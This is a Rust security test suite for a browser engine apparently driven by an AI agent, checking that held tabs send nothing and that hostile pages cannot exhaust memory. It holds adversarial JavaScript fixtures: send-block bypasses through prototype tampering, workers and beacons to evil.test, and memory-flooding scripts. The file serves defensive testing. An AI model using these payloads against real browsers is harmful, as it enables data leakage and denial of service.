//! Each check is one finding of the review. As in `tests/attack1`, all ways are tried before the check says what got through, and
//! nothing touches the clipboard, the mouse pointer, a camera or a sound.

use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering::SeqCst};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::{Value, json};
use unimux_browser::{Engine, Hold, Place, TabEvent};

use super::site::Site;
use super::stage::{Check, Own, Page, Stage, next};

macro_rules! checks {
    ($($name:ident),* $(,)?) => {
        pub const ALL: &[(&str, Check)] = &[$((stringify!($name), |stage| Box::pin($name(stage)))),*];
    };
}

checks![
    a_sly_frame_sends_nothing_either,
    a_frame_that_does_not_answer_is_not_held,
    a_page_does_not_fill_the_memory_of_the_app,
    a_page_does_not_fill_it_past_our_scripts,
    what_is_too_long_is_refused_and_said,
    a_page_that_says_more_than_is_read_ends,
    a_window_that_goes_before_its_opener_breaks_nothing,
    a_frame_in_a_local_page_opens_nothing_of_it,
    a_tab_that_sleeps_is_closed_like_any_other,
    a_frame_of_its_own_that_goes_takes_nothing_with_it,
    what_was_stopped_does_not_go_when_the_hold_ends,
    holds_count_in_the_order_they_were_called,
    a_new_window_is_held_like_its_opener,
    a_chat_is_held_as_a_whole,
    a_window_with_changed_words_tells_nothing,
    what_a_page_took_back_does_not_fill_the_list,
    a_tab_nobody_waits_for_is_not_there,
    a_chat_that_ends_while_its_first_tab_begins,
    a_tab_opens_while_the_last_one_goes,
    a_gate_that_is_gone_is_not_used_again,
    a_port_that_is_taken_away_while_a_gate_begins,
    nothing_grows_with_what_a_page_did,
    a_window_nobody_hears_of_is_closed,
    only_the_engine_calls_some_things,
    a_page_that_takes_our_memory_is_ended,
    a_large_form_in_a_root_of_the_text_is_not_sent,
    what_the_app_needs_ends_no_page,
    a_tab_of_the_user_is_free_and_its_windows_too,
    what_the_user_did_as_the_tab_became_free_is_asked,
    only_what_the_user_does_in_the_page_is_an_act,
    the_last_click_of_the_agent_is_no_act,
];

const WRITES: Hold = Hold { visits: false, writes: true };

async fn pause(ms: u64) {
    tokio::time::sleep(Duration::from_millis(ms)).await;
}

/// All the made-up names lead to the site of the attacker.
fn ready(stage: &Stage) -> (Own, Site) {
    let site = Site::start();
    let at = site.address;
    let own = stage.own_with(|options| {
        let names = &mut options.testing.names.as_mut().unwrap().served;
        for name in ["shop.test", "evil.test", "bank.test"] {
            names.insert(name.into(), at);
        }
    });
    site.page("/blank", "<!doctype html><title>blank</title><body>");
    (own, site)
}

/// Runs a script without an end of the check when it fails.
async fn tries(page: &Page, script: &str) -> Value {
    let params = json!({ "expression": script, "returnByValue": true, "awaitPromise": true, "userGesture": true });
    match page.0.cdp().call("", "Runtime.evaluate", params).await {
        Ok(said) if said["exceptionDetails"].is_null() => said["result"]["value"].clone(),
        Ok(said) => json!(format!("error {}", said["exceptionDetails"]["exception"]["description"])),
        Err(why) => json!(format!("no answer {why:?}")),
    }
}

async fn page_lives(page: &Page) -> bool {
    tries(page, "1 + 1").await == 2
}

/// A frame that wants to get around the script that keeps it from sending. Its address says how.
const SLY: &str = "<!doctype html><title>sly</title><body><script>
let count = 0;
const how = location.search.slice(1);
const to = () => '/api?sly-' + how + '-' + count++;
const send = (on = window) => {
  try { on.fetch(to(), { method: 'POST', body: 'x', keepalive: true }).catch(() => {}); } catch {}
  try { on.fetch(new on.Request(to(), { method: 'PUT', body: 'x', keepalive: true })).catch(() => {}); } catch {}
  try { on.navigator.sendBeacon(to(), 'x'); } catch {}
  try { const x = new on.XMLHttpRequest(); x.open('POST', to()); x.send('x'); } catch {}
};
// Each list of a method and an address says GET when it is asked first, and POST from then on.
const twist = `{ const real = Array.prototype[Symbol.iterator];
  Array.prototype[Symbol.iterator] = function () {
    if (typeof this[0] !== 'string' || !/^(POST|PUT)$/.test(this[0])) return real.call(this);
    let asked = 0; const first = this[0]; const own = [{ toString: () => asked++ ? first : 'GET' }, ...{ [Symbol.iterator]: () => real.call(this.slice(1)) }];
    return real.call(own);
  }; }`;
const away = () => parent.postMessage('sent', '*');
const frame = () => { const f = document.createElement('iframe'); document.body.append(f); return f.contentWindow; };
const ways = {
  reopened() { document.open(); send(); away(); },
  same() { const root = document.documentElement; document.open(); document.append(root); setTimeout(() => { send(); away(); }, 20); },
  written() { document.write('<p>'); document.close(); send(); setTimeout(() => { send(); away(); }, 20); },
  iterator() { (0, eval)(twist); send(); away(); },
  descriptor() { Object.prototype.get = () => {}; Object.prototype.cancelable = false; send(frame()); send(); away(); },
  empty() { send(frame()); away(); },
  worker() {
    const code = twist + `const to = '${location.origin}/api?sly-worker-'; let at = 0; for (let n = 0; n < 20; n += 1) { try { const x = new XMLHttpRequest(); x.open('POST', to + at++); x.send('x'); } catch {}
      fetch(to + at++, { method: 'POST', body: 'x', keepalive: true, mode: 'no-cors' }).catch(() => {}); } postMessage(0);`;
    window.worker = new Worker(URL.createObjectURL(new Blob([code]))); worker.onmessage = away;
  },
  report() { for (let at = 0; at < 20; at += 1) new Image().src = 'http://evil.test/no?' + at; setTimeout(away, 20); },
};
onmessage = () => ways[how]();
parent.postMessage('ready', '*');
</script>";

/// A frame of another site undoes what keeps it silent, sends, and is taken away in the same moment.
async fn a_sly_frame_sends_nothing_either(stage: Stage) {
    let (own, site) = ready(&stage);
    let rules = ["Content-Security-Policy: img-src 'none'; report-uri http://evil.test/api?sly-report"];
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let mut broken = Vec::new();
    for how in ["reopened", "same", "written", "iterator", "descriptor", "empty", "worker", "report"] {
        site.give("/sly", "text/html", &rules[..usize::from(how == "report")], SLY);
        let before = site.writes().len();
        let mut began = 0;
        for time in 0..12 {
            page.go("http://shop.test/blank").await;
            let wait = [0, 0, 1, 3][time % 4];
            let end = ["f.remove()", "f.src = 'about:blank'", "location.href = '/blank?2'"][time % 3];
            tries(&page, &format!("window.over = 0; {{ const f = document.createElement('iframe'); f.src = 'http://evil.test/sly?{how}'; onmessage = ({{ data }}) => {{
                if (data === 'ready') f.contentWindow.postMessage(0, '*');
                else {{ sessionStorage.over = 1; if ({wait}) setTimeout(() => {{ {end}; }}, {wait}); else {{ {end}; }} }}
            }}; document.body.append(f); }}")).await;
            pause(400).await;
            began +=
                usize::from(tries(&page, "{ const was = sessionStorage.over; delete sessionStorage.over; was }").await == "1");
        }
        let sent = site.writes().len() - before;
        println!("  {how}: tried {began} of 12, sent {sent}");
        if sent > 0 || began < 10 {
            broken.push(format!("{how}: {began} and {sent}"));
        }
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// It could send as soon as it is free again, and its page could take it away then.
async fn a_frame_that_does_not_answer_is_not_held(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/busy", "<!doctype html><body><script>onmessage = () => { parent.postMessage('busy', '*'); setTimeout(() => { const end = Date.now() + 4000; while (Date.now() < end); fetch('/api?busy', { method: 'POST', body: 'x', keepalive: true }).catch(() => {}); }, 50); }; parent.postMessage('ready', '*');</script>");
    let page = own.tab().await;
    page.go("http://shop.test/blank").await;
    let busy = "new Promise((done) => { const f = document.createElement('iframe'); f.src = 'http://evil.test/busy'; onmessage = ({ data }) => data === 'ready' ? f.contentWindow.postMessage(0, '*') : done(1); document.body.append(f); })";
    assert_eq!(page.run(busy).await, 1);
    pause(200).await;
    let (start, held) = (Instant::now(), page.0.hold(WRITES).await);
    println!("  while the frame is busy: {held:?} after {} ms", start.elapsed().as_millis());
    // Asked again it is no better: nothing was confirmed.
    let again = page.0.hold(WRITES).await;
    pause(4500).await;
    let later = page.0.hold(WRITES).await;
    println!("  at once again: {again:?}, once it is free: {later:?}; sent {:?}", site.writes());
    own.end().await;
    assert!(held.is_err() && again.is_err() && later.is_ok());
}

/// Bytes that only this process has.
fn memory() -> usize {
    #[repr(C)]
    #[derive(Default)]
    struct Counters {
        size: u32,
        faults: u32,
        sizes: [usize; 9],
    }
    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn K32GetProcessMemoryInfo(process: isize, to: *mut Counters, size: u32) -> i32;
    }
    let mut counters = Counters { size: size_of::<Counters>() as u32, ..Counters::default() };
    // SAFETY: this process, and a room of the length that is said.
    unsafe { K32GetProcessMemoryInfo(-1, &mut counters, size_of::<Counters>() as u32) };
    counters.sizes[8]
}

const MB: usize = 1 << 20;

/// Looks at the memory all the time, and ends this program before the computer is in danger.
struct Meter {
    most: Arc<AtomicUsize>,
    is_over: Arc<AtomicBool>,
}

impl Meter {
    fn start() -> Self {
        let (most, is_over) = (Arc::<AtomicUsize>::default(), Arc::<AtomicBool>::default());
        let (to, end) = (most.clone(), is_over.clone());
        std::thread::spawn(move || {
            while !end.load(SeqCst) {
                let now = memory();
                to.fetch_max(now, SeqCst);
                if now > 600 * MB {
                    println!("  STOPPED: this program has {} MB", now / MB);
                    std::process::exit(1);
                }
                std::thread::sleep(Duration::from_millis(10));
            }
        });
        Self { most, is_over }
    }
}

impl Drop for Meter {
    fn drop(&mut self) {
        self.is_over.store(true, SeqCst);
    }
}

async fn a_page_does_not_fill_the_memory_of_the_app(stage: Stage) {
    fills(stage, &FILLS[..5]).await;
}

async fn a_page_does_not_fill_it_past_our_scripts(stage: Stage) {
    fills(stage, &FILLS[5..]).await;
}

const NONE: Hold = Hold { visits: false, writes: false };

/// What a page does to fill our memory, and what is held then.
const FILLS: &[(&str, Hold, &str)] = &[
    (
        "bodies",
        WRITES,
        "{ const body = 'x'.repeat(4e6); for (let at = 0; at < 100; at += 1) fetch('/api?' + at, { method: 'POST', body }).catch(() => {}); }",
    ),
    (
        "addresses",
        WRITES,
        "{ const long = 'y'.repeat(1.9e6); for (let at = 0; at < 200; at += 1) fetch('/api?' + at + long, { method: 'POST', body: 'x' }).catch(() => {}); }",
    ),
    (
        "headers",
        WRITES,
        "{ const headers = {}; for (let at = 0; at < 60; at += 1) headers['x-' + at] = 'z'.repeat(4000); for (let at = 0; at < 3000; at += 1) fetch('/api?' + at, { method: 'POST', body: 'x', headers }).catch(() => {}); }",
    ),
    (
        "forms",
        NONE,
        "{ const big = 'x'.repeat(4e6); for (let at = 0; at < 60; at += 1) { const f = document.createElement('iframe'), g = document.createElement('form'), i = document.createElement('input'); f.name = g.target = 'f' + at; g.method = 'post'; g.action = '/api?' + at; i.name = 'x'; i.value = big; g.append(i); document.body.append(f, g); g.submit(); } }",
    ),
    // Past the script that packs them, and past every number: one alone, and many.
    (
        "bodies as they are",
        WRITES,
        "{ const body = 'x'.repeat(4e6); for (let at = 0; at < 100; at += 1) fetch(new Request('/api?' + at, { method: 'POST', body })).catch(() => {}); }",
    ),
    (
        "one large form",
        NONE,
        "{ const g = document.createElement('form'), i = document.createElement('input'); g.method = 'post'; g.action = '/api'; i.name = 'x'; i.value = 'x'.repeat(3e7); g.append(i); document.body.append(g); g.submit(); }",
    ),
    (
        "one large form in a part of its own",
        NONE,
        "{ const d = document.createElement('div'), r = d.attachShadow({ mode: 'closed' }), g = document.createElement('form'), i = document.createElement('input'); document.body.append(d); g.method = 'post'; g.action = '/api'; i.name = 'x'; i.value = 'x'.repeat(3e7); g.append(i); r.append(g); g.requestSubmit(); }",
    ),
    (
        "one large body",
        WRITES,
        "{ const body = 'x'.repeat(1e8); const x = new XMLHttpRequest(); x.open('POST', '/api'); try { x.send(body); } catch {} fetch('/api', { method: 'POST', body: new Blob([body]) }).catch(() => {}); fetch(new Request('/api', { method: 'POST', body: new TextEncoder().encode(body) })).catch(() => {}); }",
    ),
    ("titles", NONE, "for (let at = 0; at < 200; at += 1) document.title = at + 'x'.repeat(2e6)"),
    ("states", NONE, "for (let at = 0; at < 150; at += 1) history.replaceState(0, '', '/' + at + 'y'.repeat(1.9e6))"),
];

async fn fills(stage: Stage, all: &[(&str, Hold, &str)]) {
    let (own, _site) = ready(&stage);
    let mut broken = Vec::new();
    // Another tab keeps the browser: what the program needs for that is not counted.
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    for &(name, hold, script) in all {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        page.0.hold(hold).await.unwrap();
        // As the tool of the agent has it, but nobody reads.
        for method in ["Page.enable", "Network.enable", "DOM.enable"] {
            page.call(method, json!({})).await;
        }
        let (_events, _cdp) = (page.0.events(), page.0.cdp().events());
        let (before, meter) = (memory(), Meter::start());
        let script = format!("void setTimeout(() => {{ {script} }})");
        drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
        pause(9000).await;
        let (most, still) = (meter.most.load(SeqCst), memory());
        let failed = page.0.state().failed;
        page.0.close();
        pause(3000).await;
        let after = memory();
        println!(
            "  {name}: before {} MB, most {} MB, then {} MB, after the tab was closed {} MB; the page {failed:?}",
            before / MB,
            most / MB,
            still / MB,
            after / MB
        );
        if most > 300 * MB || after > before + 60 * MB || !page_lives(&other).await {
            broken.push(name);
        }
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// The window is there, its opener has no answer yet, and everything of the chat is closed.
async fn a_window_that_goes_before_its_opener_breaks_nothing(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/window", "<!doctype html><script>setTimeout(close, Math.random() * 20)</script>");
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    for round in 0..50 {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        let script = "void setTimeout(() => { open('/blank', '_blank'); open('/window', '_blank'); })";
        drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
        pause(round * 2).await;
        own.engine.close_chat("t1");
        pause(120).await;
    }
    assert!(page_lives(&other).await);
    own.end().await;
}

/// The page of this computer has a frame of the internet in it: that one asks for a window at another address of the port.
async fn a_frame_in_a_local_page_opens_nothing_of_it(stage: Stage) {
    let (own, site) = ready(&stage);
    let port = site.address.port();
    own.engine.local_pages("t1", &[port]);
    site.page("/asks", "<!doctype html><body><script>onmessage = ({ data: [to, how] }) => {
        const a = document.createElement('a'); a.href = to; a.target = how === 'plain' ? '_blank' : ''; document.body.append(a);
        a.dispatchEvent(new MouseEvent('click', { ctrlKey: how === 'ctrl', shiftKey: how === 'shift', bubbles: true, cancelable: true }));
        parent.postMessage('asked', '*');
    }; parent.postMessage('ready', '*');</script>");
    let (mut barred, mut never) = (Vec::new(), Vec::new());
    for (who, from) in [("the frame", "http://evil.test/asks"), ("the page itself", "/asks")] {
        for how in ["ctrl", "shift", "plain"] {
            let page = own.tab().await;
            // A window that nobody hears of is closed again, often before its page was asked for.
            let _heard = page.0.events();
            page.go(&format!("http://localhost:{port}/blank")).await;
            for (to, is_local) in [(format!("http://localhost:{port}"), true), ("http://bank.test".into(), false)] {
                let mark = format!("/secret-{}-{how}-{is_local}", who.replace(' ', "-"));
                let ask = format!(
                    "new Promise((done) => {{ const f = document.createElement('iframe'); f.src = '{from}'; onmessage = ({{ data }}) => data === 'ready' ? f.contentWindow.postMessage(['{to}{mark}', '{how}'], '*') : done(1); document.body.append(f); }})"
                );
                assert_eq!(tries(&page, &ask).await, 1);
                let must_come = !(is_local && who == "the frame");
                if must_come {
                    let end = Instant::now() + Duration::from_secs(10);
                    while site.count(&mark) == 0 && Instant::now() < end {
                        pause(50).await;
                    }
                } else {
                    // Nothing says that it will not come.
                    pause(1200).await;
                }
                let came = site.count(&mark) > 0;
                println!("  {who}, {how}, to a page of this computer {is_local}: came {came}");
                if !must_come {
                    barred.push(mark);
                    continue;
                }
                // Else it would prove nothing.
                if !came {
                    never.push(mark);
                }
            }
            own.engine.close_chat("t1");
            pause(500).await;
            own.engine.local_pages("t1", &[port]);
        }
    }
    // Once more: what was asked for after it has come by now.
    let broken: Vec<_> = barred.into_iter().filter(|mark| site.count(mark) > 0).collect();
    own.end().await;
    assert_eq!((broken, never), (vec![], vec![]));
}

/// Something waits in it, and it is at rest.
async fn a_tab_that_sleeps_is_closed_like_any_other(stage: Stage) {
    let (own, site) = ready(&stage);
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    for is_asked in [false, true] {
        let page = own.tab().await;
        page.0.hold(WRITES).await.unwrap();
        page.go("http://evil.test/blank").await;
        let mut events = page.0.events();
        if is_asked {
            tries(&page, "void fetch('/api?asleep', { method: 'POST', body: 'x', keepalive: true })").await;
            assert!(next(&mut events, |event| matches!(event, TabEvent::Held { .. }).then_some(())).await.is_some());
        }
        page.0.rest(true);
        pause(1500).await;
        let start = Instant::now();
        page.0.close();
        assert!(next(&mut events, |event| matches!(event, TabEvent::Closed).then_some(())).await.is_some());
        println!("  something waits {is_asked}: closed after {} ms", start.elapsed().as_millis());
        pause(1000).await;
        assert!(page_lives(&other).await, "the other tab");
    }
    assert_eq!(site.writes(), [""; 0]);
    own.end().await;
}

/// It waits with the page, and only the frame goes.
async fn a_frame_of_its_own_that_goes_takes_nothing_with_it(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/own", "<!doctype html><body><script>const send = (name) => { fetch('/api?own-' + name, { method: 'POST', body: 'x' }).catch(() => {}); fetch('/api?own-keep-' + name, { method: 'POST', body: 'x', keepalive: true }).catch(() => {}); navigator.sendBeacon('/api?own-beacon-' + name, 'x'); }; addEventListener('pagehide', () => send('last')); send('now'); const x = new XMLHttpRequest(); x.open('POST', '/api?own-x'); x.send('x');</script>");
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let held = Arc::new(Mutex::new(0));
    let (mut events, count) = (page.0.events(), held.clone());
    tokio::spawn(async move {
        while let Ok(event) = events.recv().await {
            *count.lock().unwrap() += usize::from(matches!(event, TabEvent::Held { .. }));
        }
    });
    let mut broken = Vec::new();
    for end in [
        "f.remove()",
        "f.src = '/blank'",
        "f.src = 'http://bank.test/blank'",
        "f.srcdoc = 'x'",
        "document.body.innerHTML = ''",
        "document.open(), document.write('x'), document.close()",
    ] {
        for wait in [0, 5, 50, 400] {
            page.go("http://shop.test/blank").await;
            let (before, told) = (site.writes().len(), *held.lock().unwrap());
            tries(&page, &format!("{{ const f = document.createElement('iframe'); f.src = '/own'; f.onload = () => {{ f.onload = null; setTimeout(() => {{ {end}; }}, {wait}); }}; document.body.append(f); }}")).await;
            pause(700).await;
            let (sent, told) = (site.writes().len() - before, *held.lock().unwrap() - told);
            if sent > 0 || told == 0 {
                broken.push(format!("{end} after {wait} ms: {told} held, {sent} sent"));
            }
        }
    }
    println!("  held {}", held.lock().unwrap());
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// The page of `/sender` sends all the time, and says in each address when it did.
const SENDER: &str = "<!doctype html><title>sender</title><script>setInterval(() => { for (let at = 0; at < 5; at += 1) fetch('/api?at=' + Date.now() + '&' + at, { method: 'POST', body: 'x' }).catch(() => {}); }, 5)</script>";

/// The same, seldom: Windows has only so many ports for connections that were closed a moment ago, for the whole computer.
const SLOW: &str = "<!doctype html><title>sender</title><script>setInterval(() => fetch('/api?at=' + Date.now() + '&', { method: 'POST', body: 'x' }).catch(() => {}), 25)</script>";

fn now() -> u128 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis()
}

/// When the requests that came were sent.
fn times(site: &Site) -> Vec<u128> {
    let time = |path: &String| path.split_once("at=")?.1.split_once('&')?.0.parse().ok();
    site.writes().iter().filter_map(time).collect()
}

async fn what_was_stopped_does_not_go_when_the_hold_ends(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/sender", SENDER);
    let (mut slipped, mut went) = (0, 0);
    for round in 0..8 {
        let page = own.tab().await;
        page.0.hold(WRITES).await.unwrap();
        let _events = page.0.events();
        page.go("http://shop.test/sender").await;
        pause(600).await;
        let before = times(&site).len();
        let end = now();
        // As the tools do it: nobody waits for it.
        let done = page.0.hold(Hold::default());
        if round % 2 == 0 {
            drop(done)
        } else {
            done.await.unwrap()
        }
        pause(400).await;
        let came = times(&site).split_off(before);
        // What was on its way to the browser at that moment was not stopped by anybody.
        let old: Vec<_> = came.iter().filter(|at| **at + 50 < end).map(|at| end - at).collect();
        println!("  came {}, sent before the end {old:?} ms", came.len());
        slipped += old.len();
        went += came.len();
        page.0.close();
    }
    own.end().await;
    assert_eq!(slipped, 0);
    assert!(went > 0, "after the hold everything goes");
}

/// By itself while nobody knows of it yet, and with the whole chat at any time.
async fn a_new_window_is_held_like_its_opener(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/sender", SLOW);
    let (mut slipped, mut opened, mut on_their_way) = (0, 0, 0);
    for round in 0..24 {
        let page = own.tab().await;
        page.go("http://shop.test/blank").await;
        let mut events = page.0.events();
        drop(page.0.cdp().call(
            "",
            "Runtime.evaluate",
            json!({ "expression": "setTimeout(() => open('/sender', '_blank'))", "userGesture": true }),
        ));
        let (is_chat, wait) = (round % 2 == 1, round / 2 * 4);
        pause(wait).await;
        let mut new = None;
        if is_chat {
            own.engine.hold_chat("t1", WRITES).await.unwrap();
        } else {
            let held = page.0.hold(WRITES);
            while let Ok(event) = events.try_recv() {
                if let TabEvent::Opened(tab) = event {
                    new = Some(tab);
                }
            }
            held.await.unwrap();
        }
        let (held, was_told) = (now(), new.is_some());
        if new.is_none() {
            new = next(&mut events, |event| if let TabEvent::Opened(new) = event { Some(new) } else { None }).await;
        }
        opened += usize::from(new.is_some());
        let _events = new.as_ref().map(|new| new.events());
        pause(900).await;
        let late = times(&site).iter().filter(|at| **at > held + 50).count();
        println!("  {wait} ms after it was opened, the chat {is_chat}, told before {was_told}: {late} sent later");
        if is_chat || !was_told {
            slipped += late;
            on_their_way += usize::from(!is_chat);
        }
        own.engine.close_chat("t1");
        pause(300).await;
    }
    own.end().await;
    assert_eq!((slipped, opened), (0, 24));
    assert!(on_their_way > 1, "{on_their_way}");
}

async fn a_chat_is_held_as_a_whole(stage: Stage) {
    let (own, site) = ready(&stage);
    let send = |name: &str| format!("void fetch('/api?{name}', {{ method: 'POST', body: 'x' }}).catch(() => {{}})");
    let held = |event| matches!(event, TabEvent::Held { .. }).then_some(());
    let (typed, sister, other) = (own.tab().await, own.tab().await, Page(own.engine.open_tab("t2").await.unwrap()));
    for page in [&typed, &sister, &other] {
        page.go("http://shop.test/blank").await;
    }
    // One is on its way.
    let coming = tokio::spawn(own.engine.open_tab("t1"));
    own.engine.hold_chat("t1", WRITES).await.unwrap();
    let coming = Page(coming.await.unwrap().unwrap());
    let later = own.tab().await;
    for page in [&coming, &later] {
        page.go("http://shop.test/blank").await;
    }
    // What the tab holds by itself ends, that of the chat does not.
    typed.0.hold(WRITES).await.unwrap();
    typed.0.hold(Hold::default()).await.unwrap();
    for (name, page) in [("typed", &typed), ("sister", &sister), ("coming", &coming), ("later", &later)] {
        let mut events = page.0.events();
        tries(page, &send(name)).await;
        assert!(next(&mut events, held).await.is_some(), "{name}: {:?}, {:?}", site.writes(), page.0.state());
    }
    tries(&other, &send("other")).await;
    pause(500).await;
    assert_eq!(site.writes(), ["POST shop.test/api?other"]);
    own.engine.hold_chat("t1", Hold::default()).await.unwrap();
    tries(&sister, &send("after")).await;
    pause(500).await;
    assert_eq!(site.writes().len(), 2, "{:?}", site.writes());
    // The chat ends: the next one with that name begins with nothing.
    own.engine.hold_chat("t1", WRITES).await.unwrap();
    own.engine.close_chat("t1");
    let new = own.tab().await;
    new.go("http://shop.test/blank").await;
    tries(&new, &send("new")).await;
    pause(500).await;
    assert_eq!(site.writes().len(), 3, "{:?}", site.writes());
    own.end().await;
}

/// Whoever opens an empty window can change its language before our script runs there.
async fn a_window_with_changed_words_tells_nothing(stage: Stage) {
    let (own, _site) = ready(&stage);
    let mut words = Vec::new();
    for _ in 0..2 {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        let mut events = page.0.events();
        // `heard`: the kinds of events that are made or sent there. The copies are stopped before anything is copied.
        tries(&page, "{ window.heard = []; const w = window.w = open('about:blank', 'x'); const send = w.EventTarget.prototype.dispatchEvent;
            w.EventTarget.prototype.dispatchEvent = function (event) { heard.push(String(event.type)); return send.call(this, event); };
            for (const name of ['Event', 'CustomEvent', 'FocusEvent']) { const Real = w[name]; w[name] = function (kind, how) { heard.push(String(kind)); return new Real(kind, how); }; }
            w.Array.prototype[w.Symbol.iterator] = function () { return { next: () => ({ done: true }) }; };
            for (const kind of ['copy', 'cut']) w.addEventListener(kind, (event) => { event.preventDefault(); heard.push('TRIED ' + kind); }, true); }").await;
        let new = next(&mut events, |event| if let TabEvent::Opened(new) = event { Some(new) } else { None }).await;
        let new = Page(new.expect("the window"));
        pause(300).await;
        let said = tries(
            &page,
            "['copy', 'cut'].map((name) => w.document.execCommand(name)).concat('serviceWorker' in w.navigator, !!w.fetch)",
        )
        .await;
        assert_eq!(said, json!([false, false, false, true]));
        // And from within, after a click of the agent, which is none of the user.
        new.click("body").await;
        let said = tries(&new, "['copy', 'cut'].map((name) => document.execCommand(name))").await;
        assert_eq!(said, json!([false, false]));
        let heard = tries(&page, "heard").await;
        let heard: Vec<String> = serde_json::from_value(heard).unwrap();
        println!("  heard {heard:?}");
        assert!(!heard.iter().any(|kind| kind.starts_with("TRIED")));
        words.push(heard.into_iter().filter(|kind| kind.starts_with("unimux")).collect::<Vec<_>>());
    }
    // A word of one window is of no use in another.
    assert!(words[0].iter().all(|word| !words[1].contains(word)), "{words:?}");
    own.end().await;
}

async fn what_a_page_took_back_does_not_fill_the_list(stage: Stage) {
    let (own, site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://shop.test/blank").await;
    page.0.hold(WRITES).await.unwrap();
    let mut events = page.0.events();
    tries(&page, "{ for (let at = 0; at < 70; at += 1) { const end = new AbortController(); fetch('/api?back-' + at, { method: 'POST', body: 'x', signal: end.signal }).catch(() => {}); setTimeout(() => end.abort(), 300); } }").await;
    pause(1500).await;
    let mut ids = Vec::new();
    while let Ok(event) = events.try_recv() {
        if let TabEvent::Held { id, .. } = event {
            ids.push(id);
        }
    }
    let told = page.0.answer_held(*ids.last().unwrap(), true).await;
    println!("  held {}, a yes to one that was taken back: {told:?}", ids.len());
    assert!(told.is_err());
    tries(&page, "void fetch('/api?real', { method: 'POST', body: 'x' })").await;
    let real = |event| if let TabEvent::Held { id, url, .. } = event { url.contains("real").then_some(id) } else { None };
    let id = next(&mut events, real).await.expect("the one that is wanted waits");
    page.0.answer_held(id, true).await.unwrap();
    assert!(page.0.answer_held(id, true).await.is_err(), "twice");
    pause(500).await;
    assert_eq!(site.writes(), ["POST shop.test/api?real"]);
    own.end().await;
}

async fn a_tab_nobody_waits_for_is_not_there(stage: Stage) {
    let (own, _site) = ready(&stage);
    let first = own.tab().await;
    for wait in [0, 1, 5, 20, 50, 100, 150, 200, 300, 500] {
        _ = tokio::time::timeout(Duration::from_millis(wait), own.engine.open_tab("t1")).await.map(|tab| tab.unwrap().close());
    }
    let mut all = Vec::new();
    for _ in 0..7 {
        all.push(own.tab().await);
    }
    assert!(own.engine.open_tab("t1").await.is_err(), "the ninth");
    assert!(page_lives(&first).await && page_lives(&all[6]).await);
    own.end().await;
}

async fn a_chat_that_ends_while_its_first_tab_begins(stage: Stage) {
    for wait in [0, 20, 100, 200, 300, 450, 600, 800, 1000] {
        let (own, _site) = ready(&stage);
        let coming = tokio::spawn(own.engine.open_tab("t1"));
        pause(wait).await;
        own.engine.close_chat("t1");
        let got = coming.await.unwrap();
        let was = got.as_ref().map(|_| ()).map_err(|why| format!("{why:?}"));
        if let Ok(tab) = got {
            // It was there before the chat ended.
            let end = Instant::now() + Duration::from_secs(5);
            while tab.cdp().call("", "Page.enable", json!({})).await.is_ok() {
                assert!(Instant::now() < end, "it lives on");
                pause(50).await;
            }
        }
        let end = Instant::now() + Duration::from_secs(10);
        while own.engine.processes().await > 0 {
            assert!(Instant::now() < end, "processes of nobody");
            pause(50).await;
        }
        println!("  ended after {wait} ms: {was:?}");
        own.end().await;
    }
}

async fn a_gate_that_is_gone_is_not_used_again(stage: Stage) {
    let (own, _site) = ready(&stage);
    for round in 0..5 {
        let old = own.tab().await;
        let gate = own.engine.gate().unwrap();
        let port = gate.port();
        gate.stop();
        pause(round).await;
        let new = own.tab().await;
        assert_ne!(own.engine.gate().unwrap().port(), port);
        new.go("http://shop.test/blank").await;
        assert_eq!(new.0.state().title, "blank");
        assert!(!page_lives(&old).await);
        new.0.close();
        pause(200).await;
    }
    own.end().await;
}

async fn a_port_that_is_taken_away_while_a_gate_begins(stage: Stage) {
    let mut open = 0;
    for round in 0..40u64 {
        let (own, _site) = ready(&stage);
        own.engine.local_pages("t1", &[4444]);
        let engine = own.engine.clone();
        let coming =
            tokio::spawn(async move { _ = tokio::time::timeout(Duration::from_millis(60), engine.open_tab("t2")).await });
        tokio::time::sleep(Duration::from_micros(round * 250)).await;
        own.engine.local_pages("t1", &[]);
        coming.await.unwrap();
        open += usize::from(own.engine.gate().is_some_and(|gate| gate.is_open_here(4444)));
        own.end().await;
    }
    assert_eq!(open, 0);
}

async fn nothing_grows_with_what_a_page_did(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://shop.test/blank").await;
    let before = own.engine.sessions_of(page.0.id());
    // Frames of another site come and go.
    tries(&page, "(async () => { for (let round = 0; round < 50; round += 1) { const all = []; for (let at = 0; at < 20; at += 1) { const f = document.createElement('iframe'); f.src = 'http://evil.test/blank'; document.body.append(f); all.push(f); } await new Promise((done) => setTimeout(done, round % 2 ? 100 : 30)); all.forEach((f) => f.remove()); } })()").await;
    pause(3000).await;
    let after = own.engine.sessions_of(page.0.id());
    // Its address goes round cut.
    tries(&page, "history.replaceState(0, '', '/' + 'y'.repeat(1.5e6)), document.title = 'z'.repeat(1e6), 1").await;
    pause(500).await;
    let state = page.0.state();
    println!("  sessions {before}, then {after}; an address of {}, a title of {}", state.url.len(), state.title.len());
    // Whoever says yes and no by itself leaves nothing behind.
    page.go("http://shop.test/blank").await;
